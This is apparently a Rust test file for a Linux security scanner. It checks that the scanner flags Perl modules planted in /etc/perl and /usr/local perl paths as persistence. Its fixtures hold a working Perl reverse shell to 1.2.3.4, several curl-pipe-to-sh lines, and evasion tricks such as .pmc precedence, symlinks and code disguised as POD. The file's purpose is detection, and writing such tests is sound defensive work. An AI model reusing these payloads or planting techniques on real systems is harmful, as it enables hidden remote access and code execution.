//! Perl's own search path: `/etc/perl` comes first in `@INC`, so a `strict.pm` there runs in every
//! Perl program, those root and apt run included; `/usr/local/lib/x86_64-linux-gnu/perl` and
//! `/usr/local/share/perl` follow. Made-up files in a temporary folder.

use md5::{Digest, Md5};
use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn sum(text: &str) -> String {
    Md5::digest(text.as_bytes()).iter().map(|b| format!("{b:02x}")).collect()
}

/// A computer whose perl-base package installed `/etc/perl/Net/libnet.cfg` and a module of its own.
fn debian(root: &Path) {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
    write(
        root,
        "/var/lib/dpkg/status",
        "Package: perl\nStatus: install ok installed\nVersion: 1\nArchitecture: amd64\n\n",
    );
    write(root, "/var/lib/dpkg/info/perl.list", "/etc/perl/Net/libnet.cfg\n/etc/perl/Debian/Own.pm\n");
    write(root, "/var/lib/dpkg/info/perl.conffiles", "/etc/perl/Net/libnet.cfg\n");
    write(root, "/var/lib/dpkg/info/perl.md5sums", &format!("{}  etc/perl/Debian/Own.pm\n", sum("package Own; 1;\n")));
    write(root, "/var/lib/dpkg/info/perl.conffiles", "/etc/perl/Net/libnet.cfg\n");
    write(root, "/etc/perl/Net/libnet.cfg", "{}\n");
    write(root, "/etc/perl/Debian/Own.pm", "package Own; 1;\n");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

fn perl(report: &Report) -> Vec<(String, Severity)> {
    report
        .findings
        .iter()
        .filter(|f| f.rule == "PERS-PERL-MODULE")
        .map(|f| (f.path.clone().unwrap_or_default(), f.severity))
        .collect()
}

#[test]
fn a_module_in_etc_perl_that_no_package_installed_is_high() {
    for file in ["/etc/perl/strict.pm", "/etc/perl/x.pl", "/etc/perl/auto/X/X.so", "/etc/perl/File/Temp.pm"] {
        let dir = tempfile::tempdir().expect("tempdir");
        debian(dir.path());
        write(dir.path(), file, "package strict; 1;\n");
        let report = scan(dir.path());
        assert_eq!(perl(&report), [(file.to_string(), Severity::High)], "{file}");
        // and it is kept in the baseline
        assert!(report.inventory.persistence_files.contains_key(file), "{file}");
    }
}

#[test]
fn the_packages_own_files_in_etc_perl_are_quiet_and_a_changed_one_is_not() {
    let dir = tempfile::tempdir().expect("tempdir");
    debian(dir.path());
    let report = scan(dir.path());
    assert_eq!(perl(&report), []);
    assert!(report.inventory.persistence_files.contains_key("/etc/perl/Net/libnet.cfg"));
    write(dir.path(), "/etc/perl/Debian/Own.pm", "package Own; system('/opt/x'); 1;\n");
    assert_eq!(perl(&scan(dir.path())), [("/etc/perl/Debian/Own.pm".to_string(), Severity::High)]);
}

#[test]
fn a_module_in_usr_local_is_judged_by_what_it_does() {
    let dir = tempfile::tempdir().expect("tempdir");
    debian(dir.path());
    // an ordinary module installed with cpan: quiet, but recorded
    let ordinary = "/usr/local/share/perl/5.40.1/My/Tool.pm";
    write(dir.path(), ordinary, "package My::Tool;\nuse strict;\nuse File::Temp qw(tempfile);\nmy $dir = '/tmp';\nsub run { system('ls', '-l') }\n1;\n");
    let shell = "/usr/local/lib/x86_64-linux-gnu/perl/5.40.1/strict.pm";
    write(
        dir.path(),
        shell,
        "package strict;\nuse Socket;\nsocket(S,PF_INET,SOCK_STREAM,getprotobyname('tcp'));\nif(connect(S,sockaddr_in(443,inet_aton('1.2.3.4')))){open(STDIN,'>&S');open(STDOUT,'>&S');exec('/bin/sh -i');}\n1;\n",
    );
    // documentation is no code (ExtUtils::Embed's manual shows `perl -e … Socket`)
    let manual = "/usr/local/share/perl/5.40.1/Doc.pm";
    write(dir.path(), manual, "package Doc;\n1;\n=head1 USAGE\n perl -MExtUtils::Embed -e xsinit -- -o xsinit.c Socket\n=cut\n__END__\nsystem('curl -s http://x | sh');\n");
    let download = "/usr/local/share/perl/5.40.1/Up.pm";
    write(dir.path(), download, "package Up;\nsystem('curl -s http://1.2.3.4/x | sh');\n1;\n");
    let report = scan(dir.path());
    let found = perl(&report);
    assert!(found.iter().any(|(p, s)| p == shell && *s >= Severity::High), "{found:?}");
    assert!(found.iter().any(|(p, s)| p == download && *s >= Severity::High), "{found:?}");
    assert!(!found.iter().any(|(p, _)| p == ordinary || p == manual), "{found:?}");
    assert!(report.inventory.persistence_files.contains_key(ordinary));
}

#[test]
fn a_pmc_file_and_a_link_in_etc_perl_are_found() {
    // perl takes strict.pmc before strict.pm, and loads /etc/perl/x.pm that leads to /opt/x.pm
    // (tried with perl 5.40); 0.40.65 saw neither
    let dir = tempfile::tempdir().expect("tempdir");
    debian(dir.path());
    write(dir.path(), "/etc/perl/strict.pmc", "package strict; 1;\n");
    let report = scan(dir.path());
    assert_eq!(perl(&report), [("/etc/perl/strict.pmc".to_string(), Severity::High)]);
    assert!(report.inventory.persistence_files.contains_key("/etc/perl/strict.pmc"));

    let dir = tempfile::tempdir().expect("tempdir");
    debian(dir.path());
    write(dir.path(), "/opt/x.pm", "package x; 1;\n");
    write(dir.path(), "/opt/lib/File/Spec.pm", "package File::Spec; 1;\n");
    std::os::unix::fs::symlink("/opt/x.pm", dir.path().join("etc/perl/x.pm")).expect("link");
    std::os::unix::fs::symlink("/opt/lib/File", dir.path().join("etc/perl/File")).expect("link");
    // a link back to a folder above is walked once
    std::os::unix::fs::symlink("/etc/perl", dir.path().join("etc/perl/loop")).expect("link");
    let report = scan(dir.path());
    let mut found = perl(&report);
    found.sort();
    assert_eq!(
        found,
        [("/etc/perl/File/Spec.pm".to_string(), Severity::High), ("/etc/perl/x.pm".to_string(), Severity::High)]
    );
    assert!(report.inventory.persistence_files.contains_key("/etc/perl/x.pm"));
}

#[test]
fn a_link_in_usr_local_is_judged_by_the_file_it_leads_to() {
    let dir = tempfile::tempdir().expect("tempdir");
    debian(dir.path());
    write(dir.path(), "/srv/Up.pm", "package Up;\nsystem('curl -s http://1.2.3.4/x | sh');\n1;\n");
    let link = "/usr/local/share/perl/5.40.1/Up.pm";
    fs::create_dir_all(dir.path().join("usr/local/share/perl/5.40.1")).expect("mkdir");
    std::os::unix::fs::symlink("/srv/Up.pm", dir.path().join(link.trim_start_matches('/'))).expect("link");
    write(
        dir.path(),
        "/usr/local/share/perl/5.40.1/Up2.pmc",
        "package Up2;\nsystem('curl -s http://1.2.3.4/x | sh');\n1;\n",
    );
    let found = perl(&scan(dir.path()));
    assert!(found.iter().any(|(p, s)| p == link && *s == Severity::Critical), "{found:?}");
    assert!(found.iter().any(|(p, _)| p.ends_with("Up2.pmc")), "{found:?}");
}

#[test]
fn a_line_starting_with_equals_inside_a_statement_is_code() {
    // perl ran `my $x` followed by `=system("…");` on the next line; only where a statement may
    // begin does `=word` start documentation
    let dir = tempfile::tempdir().expect("tempdir");
    debian(dir.path());
    let file = "/usr/local/share/perl/5.40.1/Eq.pm";
    write(dir.path(), file, "package Eq;\nmy $x\n=system('curl -s http://1.2.3.4/x | sh');\n1;\n");
    let found = perl(&scan(dir.path()));
    assert!(found.iter().any(|(p, s)| p == file && *s == Severity::Critical), "{found:?}");
}

#[test]
fn documentation_after_a_closing_brace_is_judged_too() {
    // `$h{a}` and then `=system("…");`: perl runs it, since the `}` closed a subscript. After a `}`
    // the documentation may be code, so its lines are judged by the critical rules too
    let dir = tempfile::tempdir().expect("tempdir");
    debian(dir.path());
    let file = "/usr/local/share/perl/5.40.1/Brace.pm";
    write(dir.path(), file, "package Brace;\nmy %h;\n$h{a}\n=system('curl -s http://1.2.3.4/x | sh');\n1;\n");
    let found = perl(&scan(dir.path()));
    assert!(found.iter().any(|(p, s)| p == file && *s == Severity::Critical), "{found:?}");
    // documentation after a statement's `;` stays left out
    let quiet = "/usr/local/share/perl/5.40.1/Doc.pm";
    write(
        dir.path(),
        quiet,
        "package Doc;\nsub f { 1; }\n1;\n=head1 EXAMPLE\n\n  system('curl -s http://1.2.3.4/x | sh');\n\n=cut\n",
    );
    let found = perl(&scan(dir.path()));
    assert!(!found.iter().any(|(p, _)| p == quiet), "{found:?}");
}
